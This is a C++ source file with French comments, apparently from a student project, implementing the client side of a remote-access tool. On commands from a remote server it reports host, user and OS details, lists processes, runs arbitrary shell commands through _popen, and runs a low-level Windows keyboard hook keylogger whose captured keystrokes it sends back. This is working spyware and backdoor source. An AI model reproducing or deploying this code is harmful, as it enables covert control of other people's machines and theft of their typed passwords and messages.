#include "LPTF_Client.hpp"
#include <iostream>
#include <string>
#include <windows.h>
#include <tlhelp32.h>
#include <lmcons.h>

// ── Variables statiques pour le keylogger ────────────────────────────────────
static HHOOK        keyboardHook = nullptr;
static std::string  keylogBuffer;

// ── Callback du hook clavier ─────────────────────────────────────────────────
static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* kb = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);
        keylogBuffer += "[" + std::to_string(kb->vkCode) + "]";
    }
    return CallNextHookEx(keyboardHook, nCode, wParam, lParam);
}

// ── Constructeur par défaut ──────────────────────────────────────────────────
LPTF_Client::LPTF_Client()
    : _keylogging(false)
{
}

// ── Constructeur par copie ───────────────────────────────────────────────────
LPTF_Client::LPTF_Client(const LPTF_Client& other)
    : _socket(other._socket)
    , _keylogging(other._keylogging)
{
}

// ── Opérateur d'affectation ──────────────────────────────────────────────────
LPTF_Client& LPTF_Client::operator=(const LPTF_Client& other)
{
    if (this != &other) {
        _socket     = other._socket;
        _keylogging = other._keylogging;
    }
    return *this;
}

// ── Destructeur ──────────────────────────────────────────────────────────────
LPTF_Client::~LPTF_Client()
{
    if (_keylogging)
        stopKeylog();
    disconnect();
}

// ── connect() ────────────────────────────────────────────────────────────────
bool LPTF_Client::connect(const std::string& ip, int port)
{
    return _socket.connectTo(ip, port);
}

// ── disconnect() ─────────────────────────────────────────────────────────────
void LPTF_Client::disconnect()
{
    _socket.disconnect();
}

// ── getSysInfo() ─────────────────────────────────────────────────────────────
std::string LPTF_Client::getSysInfo()
{
    char hostname[256];
    gethostname(hostname, sizeof(hostname));

    char username[UNLEN + 1];
    DWORD usernameLen = UNLEN + 1;
    GetUserNameA(username, &usernameLen);

    OSVERSIONINFOA osInfo;
    osInfo.dwOSVersionInfoSize = sizeof(osInfo);
    GetVersionExA(&osInfo);

    std::string result;
    result += "Hostname : " + std::string(hostname) + "\n";
    result += "Username : " + std::string(username) + "\n";
    result += "OS       : Windows " + std::to_string(osInfo.dwMajorVersion)
           + "." + std::to_string(osInfo.dwMinorVersion);

    return result;
}

// ── getProcessList() ─────────────────────────────────────────────────────────
std::string LPTF_Client::getProcessList()
{
    std::string result;

    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
        return "Erreur snapshot processus";

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(snapshot, &pe)) {
        do {
            result += std::to_string(pe.th32ProcessID)
                   + " - " + pe.szExeFile + "\n";
        } while (Process32Next(snapshot, &pe));
    }

    CloseHandle(snapshot);
    return result;
}

// ── execCommand() ────────────────────────────────────────────────────────────
std::string LPTF_Client::execCommand(const std::string& cmd)
{
    std::string result;
    char buffer[256];

    FILE* pipe = _popen(cmd.c_str(), "r");
    if (!pipe)
        return "Erreur exécution commande";

    while (fgets(buffer, sizeof(buffer), pipe) != nullptr)
        result += buffer;

    _pclose(pipe);
    return result;
}

// ── startKeylog() ────────────────────────────────────────────────────────────
void LPTF_Client::startKeylog()
{
    _keylogging  = true;
    keylogBuffer = "";
    keyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
}

// ── stopKeylog() ─────────────────────────────────────────────────────────────
void LPTF_Client::stopKeylog()
{
    _keylogging = false;
    if (keyboardHook) {
        UnhookWindowsHookEx(keyboardHook);
        keyboardHook = nullptr;
    }
}

// ── run() ────────────────────────────────────────────────────────────────────
void LPTF_Client::run()
{
    while (_socket.isRunning()) {
        std::vector<uint8_t> data = _socket.receiveRawData();
        if (data.empty())
            break;

        LPTF_Packet request;
        if (!request.deserialize(data))
            continue;

        LPTF_Packet response;
        response.setStatus(PacketStatus::SUCCESS);

        switch (request.getType()) {
            case PacketType::GET_SYSINFO:
                response.setType(PacketType::RES_SYSINFO);
                response.setPayload(getSysInfo());
                break;

            case PacketType::GET_PROCESSES:
                response.setType(PacketType::RES_PROCESSES);
                response.setPayload(getProcessList());
                break;

            case PacketType::EXEC_CMD:
                response.setType(PacketType::RES_CMD);
                response.setPayload(execCommand(request.getPayloadStr()));
                break;

            case PacketType::START_KEYLOG:
                startKeylog();
                response.setType(PacketType::RES_KEYLOG);
                response.setPayload("Keylog démarré");
                break;

            case PacketType::STOP_KEYLOG:
                stopKeylog();
                response.setType(PacketType::RES_KEYLOG);
                response.setPayload(keylogBuffer);
                break;

            default:
                response.setType(PacketType::PACKET_ERROR);
                response.setStatus(PacketStatus::PACKET_ERROR);
                break;
        }

        _socket.sendRawData(response.serialize());

        // Pompage des messages Windows nécessaire pour le hook clavier
        if (_keylogging) {
            MSG msg;
            while (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE))
                DispatchMessage(&msg);
        }
    }
}

// ── isKeylogging() ───────────────────────────────────────────────────────────
bool LPTF_Client::isKeylogging() const
{
    return _keylogging;
}